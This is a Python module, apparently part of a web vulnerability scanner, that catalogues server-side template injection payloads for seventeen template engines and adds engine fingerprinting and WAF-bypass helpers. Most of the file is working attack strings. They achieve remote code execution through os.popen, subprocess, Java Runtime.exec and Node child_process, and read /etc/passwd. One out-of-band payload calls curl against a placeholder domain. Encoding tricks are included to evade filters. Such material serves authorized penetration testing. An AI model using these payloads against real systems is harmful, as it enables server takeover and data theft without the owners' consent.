"""Server-Side Template Injection (SSTI) advanced payloads and detection."""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any
from enum import Enum
import re


class TemplateEngine(str, Enum):
    """Supported template engines."""
    JINJA2 = "jinja2"
    TWIG = "twig"
    FREEMARKER = "freemarker"
    VELOCITY = "velocity"
    SMARTY = "smarty"
    MAKO = "mako"
    THYMELEAF = "thymeleaf"
    PUG = "pug"
    EJS = "ejs"
    HANDLEBARS = "handlebars"
    MUSTACHE = "mustache"
    DOT = "dot"
    NUNJUCKS = "nunjucks"
    SLIM = "slim"
    ERB = "erb"
    LIQUID = "liquid"
    RAZOR = "razor"
    UNKNOWN = "unknown"


@dataclass
class SstiPayload:
    """An SSTI payload for a specific engine."""
    engine: TemplateEngine
    name: str
    payload: str
    description: str
    blind: bool = False
    oob: bool = False
    rce: bool = False
    severity: str = "high"


@dataclass
class SstiDetectionResult:
    """Result of SSTI detection."""
    engine: TemplateEngine | None
    vulnerable: bool
    payload_used: str | None
    evidence: str | None
    confidence: int
    rce_possible: bool = False
    blind_possible: bool = False


# Comprehensive SSTI payloads by engine
SSTI_PAYLOADS: dict[TemplateEngine, list[SstiPayload]] = {
    TemplateEngine.JINJA2: [
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="basic_probe",
            payload="{{7*7}}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="config_access",
            payload="{{config}}",
            description="Access Flask/Django config object",
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="self_object",
            payload="{{self}}",
            description="Access self object",
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="request_object",
            payload="{{request}}",
            description="Access request object (Flask)",
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="class_pollution",
            payload="{{''.__class__.__mro__[1].__subclasses__()}}",
            description="Python class introspection for RCE",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="rce_subprocess",
            payload="{{''.__class__.__mro__[1].__subclasses__()[396]('cat /etc/passwd',shell=True,stdout=-1).communicate()}}",
            description="RCE via subprocess.Popen (index may vary)",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="rce_os_system",
            payload="{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            description="RCE via os.popen",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="blind_sleep",
            payload="{{''.__class__.__mro__[1].__subclasses__()[396]('sleep 10',shell=True,stdout=-1).communicate()}}",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="oob_dns",
            payload="{{''.__class__.__mro__[1].__subclasses__()[396]('curl http://{{domain}}/{{rand}}',shell=True,stdout=-1).communicate()}}",
            description="Out-of-band DNS exfiltration",
            oob=True,
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="filter_bypass_brackets",
            payload="{{[].__class__.__mro__[1].__subclasses__()}}",
            description="Bypass filters blocking quotes",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.JINJA2,
            name="filter_bypass_attr",
            payload="{{request|attr('application')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}",
            description="Bypass filters using |attr filter",
            rce=True,
        ),
    ],
    TemplateEngine.TWIG: [
        SstiPayload(
            engine=TemplateEngine.TWIG,
            name="basic_probe",
            payload="{{7*7}}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.TWIG,
            name="rce_exec",
            payload="{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
            description="RCE via filter callback",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.TWIG,
            name="rce_shell_exec",
            payload="{{['id']|filter('system')}}",
            description="RCE via system filter",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.TWIG,
            name="rce_proc_open",
            payload="{{_self.env.registerUndefinedFilterCallback('proc_open')}}{{_self.env.getFilter('id')}}",
            description="RCE via proc_open",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.TWIG,
            name="blind_sleep",
            payload="{{_self.env.registerUndefinedFilterCallback('sleep')}}{{_self.env.getFilter('10')}}",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
    ],
    TemplateEngine.FREEMARKER: [
        SstiPayload(
            engine=TemplateEngine.FREEMARKER,
            name="basic_probe",
            payload="${7*7}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.FREEMARKER,
            name="rce_execute",
            payload="${'freemarker.template.utility.Execute'?new()('id')}",
            description="RCE via Execute class",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.FREEMARKER,
            name="rce_object_constructor",
            payload="${'java.lang.Runtime'.getRuntime().exec('id')}",
            description="RCE via Java Runtime",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.FREEMARKER,
            name="blind_sleep",
            payload="${'java.lang.Thread'.sleep(10000)}",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.FREEMARKER,
            name="oob_dns",
            payload="${'java.net.InetAddress'.getByName('{{domain}}')}",
            description="Out-of-band DNS lookup",
            oob=True,
            rce=True,
        ),
    ],
    TemplateEngine.VELOCITY: [
        SstiPayload(
            engine=TemplateEngine.VELOCITY,
            name="basic_probe",
            payload="#set($x=7*7)${x}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.VELOCITY,
            name="rce_runtime",
            payload="#set($rt=$class.inspect('java.lang.Runtime').getRuntime())$rt.exec('id')",
            description="RCE via Java Runtime",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.VELOCITY,
            name="rce_process_builder",
            payload="#set($pb='java.lang.ProcessBuilder'.class.newInstance(['id']))$pb.start()",
            description="RCE via ProcessBuilder",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.VELOCITY,
            name="blind_sleep",
            payload="#set($t='java.lang.Thread'.class.getMethod('sleep', 'long'))$t.invoke(null, 10000)",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
    ],
    TemplateEngine.SMARTY: [
        SstiPayload(
            engine=TemplateEngine.SMARTY,
            name="basic_probe",
            payload="{7*7}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.SMARTY,
            name="rce_php",
            payload="{php}echo system('id');{/php}",
            description="RCE via PHP tag (if enabled)",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.SMARTY,
            name="rce_system",
            payload="{system('id')}",
            description="RCE via system function (if allowed)",
            rce=True,
        ),
    ],
    TemplateEngine.MAKO: [
        SstiPayload(
            engine=TemplateEngine.MAKO,
            name="basic_probe",
            payload="${7*7}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.MAKO,
            name="rce_python",
            payload="${__import__('os').popen('id').read()}",
            description="RCE via Python import",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.MAKO,
            name="blind_sleep",
            payload="${__import__('time').sleep(10)}",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
    ],
    TemplateEngine.THYMELEAF: [
        SstiPayload(
            engine=TemplateEngine.THYMELEAF,
            name="basic_probe",
            payload="${7*7}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.THYMELEAF,
            name="rce_spring",
            payload="${T(java.lang.Runtime).getRuntime().exec('id')}",
            description="RCE via Spring EL",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.THYMELEAF,
            name="blind_sleep",
            payload="${T(java.lang.Thread).sleep(10000)}",
            description="Blind RCE via sleep",
            blind=True,
            rce=True,
        ),
    ],
    TemplateEngine.PUG: [
        SstiPayload(
            engine=TemplateEngine.PUG,
            name="basic_probe",
            payload="#{7*7}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.PUG,
            name="rce_js",
            payload="#{require('child_process').execSync('id')}",
            description="RCE via Node.js child_process",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.PUG,
            name="blind_sleep",
            payload="#{setTimeout(() => {}, 10000)}",
            description="Blind via setTimeout",
            blind=True,
        ),
    ],
    TemplateEngine.EJS: [
        SstiPayload(
            engine=TemplateEngine.EJS,
            name="basic_probe",
            payload="<%= 7*7 %>",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.EJS,
            name="rce_js",
            payload="<%= require('child_process').execSync('id') %>",
            description="RCE via Node.js child_process",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.EJS,
            name="blind_sleep",
            payload="<%= setTimeout(() => {}, 10000) %>",
            description="Blind via setTimeout",
            blind=True,
        ),
    ],
    TemplateEngine.HANDLEBARS: [
        SstiPayload(
            engine=TemplateEngine.HANDLEBARS,
            name="basic_probe",
            payload="{{7*7}}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.HANDLEBARS,
            name="prototype_pollution",
            payload="{{constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}",
            description="RCE via prototype pollution",
            rce=True,
        ),
    ],
    TemplateEngine.MUSTACHE: [
        SstiPayload(
            engine=TemplateEngine.MUSTACHE,
            name="basic_probe",
            payload="{{7*7}}",
            description="Basic arithmetic evaluation (logic-less, unlikely to work)",
        ),
    ],
    TemplateEngine.DOT: [
        SstiPayload(
            engine=TemplateEngine.DOT,
            name="basic_probe",
            payload="{{= 7*7 }}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.DOT,
            name="rce_js",
            payload="{{= require('child_process').execSync('id') }}",
            description="RCE via Node.js child_process",
            rce=True,
        ),
    ],
    TemplateEngine.NUNJUCKS: [
        SstiPayload(
            engine=TemplateEngine.NUNJUCKS,
            name="basic_probe",
            payload="{{7*7}}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.NUNJUCKS,
            name="rce_js",
            payload="{{range.constructor('return global.process.mainModule.require(\"child_process\").execSync(\"id\")')()}}",
            description="RCE via constructor",
            rce=True,
        ),
    ],
    TemplateEngine.SLIM: [
        SstiPayload(
            engine=TemplateEngine.SLIM,
            name="basic_probe",
            payload="= 7*7",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.SLIM,
            name="rce_ruby",
            payload="= `id`",
            description="RCE via Ruby backticks",
            rce=True,
        ),
    ],
    TemplateEngine.ERB: [
        SstiPayload(
            engine=TemplateEngine.ERB,
            name="basic_probe",
            payload="<%= 7*7 %>",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.ERB,
            name="rce_ruby",
            payload="<%= `id` %>",
            description="RCE via Ruby backticks",
            rce=True,
        ),
        SstiPayload(
            engine=TemplateEngine.ERB,
            name="rce_system",
            payload="<%= system('id') %>",
            description="RCE via system",
            rce=True,
        ),
    ],
    TemplateEngine.LIQUID: [
        SstiPayload(
            engine=TemplateEngine.LIQUID,
            name="basic_probe",
            payload="{{ 7 | times: 7 }}",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.LIQUID,
            name="rce_ruby",
            payload="{{ 'id' | system }}",
            description="RCE via system filter (if available)",
            rce=True,
        ),
    ],
    TemplateEngine.RAZOR: [
        SstiPayload(
            engine=TemplateEngine.RAZOR,
            name="basic_probe",
            payload="@(7*7)",
            description="Basic arithmetic evaluation",
        ),
        SstiPayload(
            engine=TemplateEngine.RAZOR,
            name="rce_csharp",
            payload="@System.Diagnostics.Process.Start(\"cmd\", \"/c id\")",
            description="RCE via C# Process.Start",
            rce=True,
        ),
    ],
}


# Detection patterns for identifying template engines from error messages
ENGINE_ERROR_PATTERNS: dict[TemplateEngine, list[str]] = {
    TemplateEngine.JINJA2: [
        r"jinja2\.exceptions",
        r"TemplateSyntaxError",
        r"UndefinedError",
        r"TemplateNotFound",
        r"jinja2\.environment",
    ],
    TemplateEngine.TWIG: [
        r"Twig_Error",
        r"Twig\Error",
        r"Unexpected token",
        r"Twig_Template",
    ],
    TemplateEngine.FREEMARKER: [
        r"freemarker\.core",
        r"freemarker\.template",
        r"TemplateException",
        r"InvalidReferenceException",
    ],
    TemplateEngine.VELOCITY: [
        r"org\.apache\.velocity",
        r"VelocityException",
        r"ParseErrorException",
        r"ResourceNotFoundException",
    ],
    TemplateEngine.SMARTY: [
        r"SmartyException",
        r"Smarty_CompilerException",
        r"Smarty_TemplateException",
    ],
    TemplateEngine.MAKO: [
        r"mako\.exceptions",
        r"MakoException",
        r"TemplateSyntaxException",
    ],
    TemplateEngine.THYMELEAF: [
        r"org\.thymeleaf",
        r"TemplateProcessingException",
        r"TemplateInputException",
    ],
    TemplateEngine.PUG: [
        r"pug:",
        r"Jade",
        r"Unexpected token",
    ],
    TemplateEngine.EJS: [
        r"ejs:",
        r"EJS",
        r"Could not find include file",
    ],
    TemplateEngine.HANDLEBARS: [
        r"Handlebars",
        r"Parse error",
        r"Unexpected token",
    ],
    TemplateEngine.MUSTACHE: [
        r"Mustache",
        r"Parse error",
    ],
    TemplateEngine.DOT: [
        r"doT",
        r"doT\.js",
    ],
    TemplateEngine.NUNJUCKS: [
        r"nunjucks",
        r"Nunjucks",
        r"Template render error",
    ],
    TemplateEngine.SLIM: [
        r"Slim::",
        r"Slim",
    ],
    TemplateEngine.ERB: [
        r"ERB",
        r"ActionView::Template::Error",
    ],
    TemplateEngine.LIQUID: [
        r"Liquid::",
        r"Liquid Error",
    ],
    TemplateEngine.RAZOR: [
        r"Razor",
        r"System\.Web\.Razor",
        r"Template compilation error",
    ],
}


def detect_engine_from_error(error_text: str) -> list[TemplateEngine]:
    """Detect template engine from error message."""
    detected = []
    error_lower = error_text.lower()

    for engine, patterns in ENGINE_ERROR_PATTERNS.items():
        for pattern in patterns:
            if re.search(pattern, error_text, re.IGNORECASE):
                detected.append(engine)
                break

    return detected


def detect_engine_from_response(response_text: str) -> list[TemplateEngine]:
    """Detect template engine from successful response (reflected payload)."""
    detected = []

    # Check for arithmetic evaluation
    if "49" in response_text:
        # Could be any engine that evaluated 7*7
        pass

    # Engine-specific markers
    engine_markers = {
        TemplateEngine.JINJA2: [r"config", r"request", r"session", r"g\.?"],
        TemplateEngine.TWIG: [r"_self", r"Twig"],
        TemplateEngine.FREEMARKER: [r"freemarker", r"TemplateModel"],
        TemplateEngine.VELOCITY: [r"VelocityContext", r"\$"],
        TemplateEngine.MAKO: [r"mako", r"Context"],
        TemplateEngine.THYMELEAF: [r"thymeleaf", r"Spring"],
        TemplateEngine.PUG: [r"pug", r"jade"],
        TemplateEngine.EJS: [r"ejs"],
        TemplateEngine.HANDLEBARS: [r"Handlebars"],
        TemplateEngine.NUNJUCKS: [r"nunjucks"],
    }

    for engine, markers in engine_markers.items():
        for marker in markers:
            if re.search(marker, response_text, re.IGNORECASE):
                detected.append(engine)
                break

    return detected


def get_payloads_for_engine(engine: TemplateEngine, include_rce: bool = True,
                            include_blind: bool = True, include_oob: bool = True) -> list[SstiPayload]:
    """Get payloads for a specific engine."""
    payloads = SSTI_PAYLOADS.get(engine, [])

    filtered = []
    for p in payloads:
        if p.rce and not include_rce:
            continue
        if p.blind and not include_blind:
            continue
        if p.oob and not include_oob:
            continue
        filtered.append(p)

    return filtered


def get_all_payloads(include_rce: bool = True, include_blind: bool = True,
                     include_oob: bool = True) -> list[SstiPayload]:
    """Get all payloads across all engines."""
    all_payloads = []
    for engine_payloads in SSTI_PAYLOADS.values():
        for p in engine_payloads:
            if p.rce and not include_rce:
                continue
            if p.blind and not include_blind:
                continue
            if p.oob and not include_oob:
                continue
            all_payloads.append(p)
    return all_payloads


# WAF bypass techniques
WAF_BYPASS_TECHNIQUES = {
    "case_variation": lambda p: p.replace("{{", "{{").replace("}}", "}}").upper(),
    "whitespace": lambda p: p.replace("{{", "{{ ").replace("}}", " }}"),
    "comments": lambda p: p.replace("{{", "{{/*comment*/").replace("}}", "/*comment*/}}"),
    "encoding": lambda p: p.replace("{{", "%7B%7B").replace("}}", "%7D%7D"),
    "double_encoding": lambda p: p.replace("{{", "%257B%257B").replace("}}", "%257D%257D"),
    "null_bytes": lambda p: p.replace("{{", "{{%00").replace("}}", "%00}}"),
    "bracket_variation": lambda p: p.replace("{{", "{ {").replace("}}", "} }"),
}


def apply_waf_bypass(payload: str, technique: str) -> str:
    """Apply WAF bypass technique to payload."""
    if technique in WAF_BYPASS_TECHNIQUES:
        return WAF_BYPASS_TECHNIQUES[technique](payload)
    return payload


# Common blind detection patterns
BLIND_DETECTION_PATTERNS = {
    "sleep": [
        "sleep",
        "waitfor",
        "pg_sleep",
        "dbms_pipe.receive_message",
        "WAITFOR DELAY",
    ],
    "dns": [
        "curl",
        "wget",
        "nslookup",
        "dig",
        "host",
        "resolve",
        "InetAddress",
        "getByName",
    ],
    "http": [
        "http.request",
        "urllib",
        "requests",
        "net.http",
        "HttpClient",
        "WebClient",
    ],
}


def is_blind_payload(payload: str) -> bool:
    """Check if payload appears to be a blind detection attempt."""
    payload_lower = payload.lower()
    for category, patterns in BLIND_DETECTION_PATTERNS.items():
        for pattern in patterns:
            if pattern.lower() in payload_lower:
                return True
    return False